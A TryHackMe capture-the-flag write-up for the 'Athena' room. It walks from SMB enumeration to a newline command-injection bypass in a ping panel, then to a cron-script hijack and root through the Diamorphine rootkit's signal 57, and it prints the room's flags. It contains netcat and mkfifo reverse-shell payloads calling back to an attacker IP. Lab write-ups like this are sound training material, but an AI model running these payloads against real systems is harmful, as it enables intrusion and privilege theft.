# Athena - TryHackMe Writeup

## Challenge Information

| Field | Details |
| :--- | :--- |
| **Room Name** | Athena |
| **Platform** | TryHackMe |
| **Category** | Boot2root |
| **Difficulty** | Medium |
| **Target Hostname** | `target.thm` |
| **Operating System** | Linux (Ubuntu) |
| **Author** | MatheuZSec |
https://tryhackme.com/room/4th3n4?vccr=2

---
	Add : `IP       target.thm`   on /etc/hosts file
## Reconnaissance

To identify exposed services and software versions on `target.thm`, an aggressive `nmap` scan with service/version detection was executed:

```bash
nmap -sV -A -vv target.thm -oN nmap_port
```

```text
PORT    STATE SERVICE     REASON         VERSION
22/tcp  open  ssh         syn-ack ttl 62 OpenSSH 8.2p1 Ubuntu 4ubuntu0.5 (Ubuntu
80/tcp  open  http        syn-ack ttl 62 Apache httpd 2.4.41 ((Ubuntu))
|_http-title: Athena - Gods of olympus
| http-methods:
|_  Supported Methods: GET POST OPTIONS HEAD
|_http-server-header: Apache/2.4.41 (Ubuntu)
139/tcp open  netbios-ssn syn-ack ttl 62 Samba smbd 4
445/tcp open  netbios-ssn syn-ack ttl 62 Samba smbd 4
```

Four ports are open: SSH (`22`), HTTP (`80`) running Apache 2.4.41 on Ubuntu, and SMB (`139`, `445`) running Samba 4. Enumerating the web server and SMB shares is the natural next step.

---

## Enumeration

### HTTP (Port 80)

Browsing to `http://target.thm/` displays a static informational page titled **Athena - Gods of Olympus** with no obvious interactive functionality or forms.

![Athena homepage on port 80](Attachment/web.png)

### SMB (Ports 139, 445)

To check for accessible network shares, `enum4linux` was run against `target.thm`:

```bash
enum4linux -S target.thm
```

![enum4linux share enumeration showing public share](Attachment/public.png)

The `public` share allows both mapping and listing (`Mapping: OK`, `Listing: OK`). Connecting anonymously with `smbclient` revealed a text file named `msg_for_administrator.txt`:

```bash
smbclient //target.thm/public
```

![smbclient anonymous login and file download](Attachment/Screenshot%20From%202026-12-16%2019-21-56.png)

After downloading `msg_for_administrator.txt`, its contents revealed a hidden web application path:

```bash
cat msg_for_administrator.txt
```

```text
Dear Administrator,

I would like to inform you that a new Ping system is being developed and I left the corresponding application in a specific path, which can be accessed through the following address: /myrouterpanel

Yours sincerely,

Athena
Intern
```

### Hidden Web Application (`/myrouterpanel`)

Navigating to `http://target.thm/myrouterpanel/` presents a **Simple Router Panel** containing a **Ping Tool** form.

![Simple Router Panel ping tool](Attachment/ping%20page.png)

Submitting an IP address (such as `8.8.8.8`) posts to `/myrouterpanel/ping.php` and renders the raw output of the system `ping` command.

![ping.php output for 8.8.8.8](Attachment/ping%20php.png)

---

## Vulnerability Identification

Because `ping.php` passes user input to a system `ping` command, the `ip` parameter was tested for OS command injection using Burp Suite. Sending a pipe character (`|`) in `ip=8.8.8.8+%7C+id&submit=` was blocked with the response `Attempt hacking!`.

![Burp Suite showing Attempt hacking! response for pipe character](Attachment/Screenshot%20From%202026-12-16%2019-33-11.png)

This indicates input filtering on common shell metacharacters. Testing alternative command separators revealed that a URL-encoded newline (`%0A`) is not filtered:

```text
ip=8.8.8.8%0Aid&submit=
```

*(Note: The `id` command output itself was not captured in the raw notes, but the `%0A` bypass was used directly to obtain a reverse shell below.)*

---

## Exploitation and Initial Access

Using the `%0A` newline injection in the `ip` parameter, a Netcat reverse shell payload was sent to connect back to the attacker listener on port `9001`:

```text
ip=127.0.0.1%0Anc%20192.168.128.98%209001%20-e%20%2Fbin%2Fbash&submit=
```

With `rlwrap nc -lnvp 9001` listening locally, the target connected back and provided a shell as `www-data`:

![Reverse shell received as www-data](Attachment/Screenshot%20From%202026-12-16%2019-48-24.png)

The shell was stabilized using Python's `pty` module:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

Inspecting `ping.php` on the server confirmed why `|` had been blocked while `%0A` succeeded — `containsMaliciousCharacters()` only checks for `;`, `&`, and `|`:

![Source code of ping.php showing character blacklist](Attachment/Screenshot%20From%202026-12-16%2019-52-00.png)

---

## Privilege Escalation

### Lateral Movement: 
`www-data` to `athena`

Initial local enumeration included fetching `linpeas.sh` (`wget http://192.168.128.98:8000/linpeas.sh`; execution output was not captured in the notes) and checking `/etc/passwd` to identify local users with login shells:

```bash
cat /etc/passwd
```

```text
root:x:0:0:root:/root:/bin/bash
...
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
...
athena:x:1001:1001::/home/athena:/bin/bash
```

User `athena` (`UID=1001`) has `/bin/bash`. To monitor for background jobs or cron tasks running as `athena`, `pspy64` was downloaded to `/tmp`  and executed:

```bash
www-data@routerpanel:/var/www/html/myrouterpanel$ cd /tmp
www-data@routerpanel:/tmp$ wget http://192.168.128.98:8000/pspy64
--2026-12-17 04:53:34--  http://192.168.128.98:8000/pspy64
Connecting to 192.168.128.98:8000... connected.
HTTP request sent, awaiting response... 200 OK
Length: 3104768 (3.0M) [application/octet-stream]
Saving to: ‘pspy64’

pspy64              100%[===================>]   2.96M  66.8KB/s    in 58s

2026-12-17 04:54:33 (52.0 KB/s) - ‘pspy64’ saved [3104768/3104768]

www-data@routerpanel:/tmp$ chmod +x pspy64
www-data@routerpanel:/tmp$ ./pspy64
pspy - version: v1.2.1 - Commit SHA: f9e6a1590a4312b9faa093d8dc84e19567977a6d
```

`pspy64` observed `UID=1001` (`athena`) periodically executing `/usr/share/backup/backup.sh`:

```text
2026/12/17 04:55:59 CMD: UID=1001  PID=1503   | /bin/bash /usr/share/backup/backup.sh
```

![pspy64 output showing backup.sh executed by UID 1001](Attachment/backup.png)

Checking permissions and contents of `/usr/share/backup/backup.sh` revealed that the script is owned by `www-data`:

```bash
ls -la /usr/share/backup/backup.sh
```

```text
-rwxr-xr-x 1 www-data athena 258 May 28  2023 /usr/share/backup/backup.sh
```

```bash
cat /usr/share/backup/backup.sh
```

```bash
#!/bin/bash

backup_dir_zip=~/backup

mkdir -p "$backup_dir_zip"

cp -r /home/athena/notes/* "$backup_dir_zip"

zip -r "$backup_dir_zip/notes_backup.zip" "$backup_dir_zip"

rm /home/athena/backup/*.txt
rm /home/athena/backup/*.sh

echo "Backup completed..."
```

Because `www-data` owns `/usr/share/backup/backup.sh`, it can overwrite the script with a reverse shell payload:

```bash
echo "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/bash -i 2>&1|nc 192.168.128.98 9001 >/tmp/f" > /usr/share/backup/backup.sh
```

When the scheduled task next executed `backup.sh`, a reverse shell as `athena` was received on `nc -lvnp 9001`:

![Reverse shell received as athena](Attachment/Screenshot%20From%202026-12-17%2018-35-41.png)

---

### Privilege Escalation: `athena` to `root`

Checking `sudo` privileges for `athena` revealed passwordless permission to load a specific kernel module:

```bash
sudo -l
```

```text
Matching Defaults entries for athena on routerpanel:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User athena may run the following commands on routerpanel:
    (root) NOPASSWD: /usr/sbin/insmod /mnt/.../secret/venom.ko
```

Inspecting `/mnt/.../secret/venom.ko` with `modinfo` and checking the running kernel version (`uname -r`) showed that `venom.ko` is a compiled version of the **Diamorphine** LKM rootkit (`https://github.com/m0nad/Diamorphine`) matching kernel `5.15.0-69-generic`:

```bash
ls -la venom.ko
```

```text
-rw-r--r-- 1 root root 504616 Apr 17  2023 venom.ko
```

```bash
modinfo venom.ko
```

```text
filename:       /mnt/.../secret/venom.ko
description:    LKM rootkit
author:         m0nad
license:        Dual BSD/GPL
srcversion:     93A81462832D4CF52F916D7
depends:
retpoline:      Y
name:           venom
vermagic:       5.15.0-69-generic SMP mod_unload modversions
```

```bash
uname -r
```

```text
5.15.0-69-generic
```

To determine the exact signal number compiled into `venom.ko` (Diamorphine hooks the `kill` syscall and grants root when sent a specific signal), the module was transferred off the target via a temporary HTTP server on port `8000`:

![Directory listing serving venom.ko on port 8000](Attachment/venom.png)

The binary was then uploaded to **Decompiler Explorer** (`dogbolt.org`) for static analysis, which revealed functions including `give_root()`, `hacked_kill()`, `hacked_getdents64()`, and `module_hide()`.

![Decompiler Explorer output for venom.ko](Attachment/Screenshot%20From%202026-12-17%2019-06-34.png)

**Approach (Reconstructed Static Analysis):** In `hacked_kill`, a decompiler or disassembler shows the syscall hook comparing the signal argument (`rax`) against `0x39` before calling `give_root()`:

```c
if (rax == 0x39)
{
    give_root();
    return;
}
```

Converting `0x39` from hexadecimal to decimal gives **57**. Loading `venom.ko` with `sudo` and sending signal `57` elevates the current shell to `root`:

```bash
sudo /usr/sbin/insmod /mnt/.../secret/venom.ko
kill -57 0
whoami
ls /root
cat /root/root.txt
```

![Loading venom.ko, triggering signal 57, and reading root.txt](Attachment/Screenshot%20From%202026-12-17%2019-23-33.png)

---

## Flags and Completion

- **User Flag:** `857c4a4fbac638afb6c7ee45eb3e1a28`
- **Root Flag:** `aecd4a3497cd2ec4bc71a2315030bd48`

Stay Curious, Stay Secure!
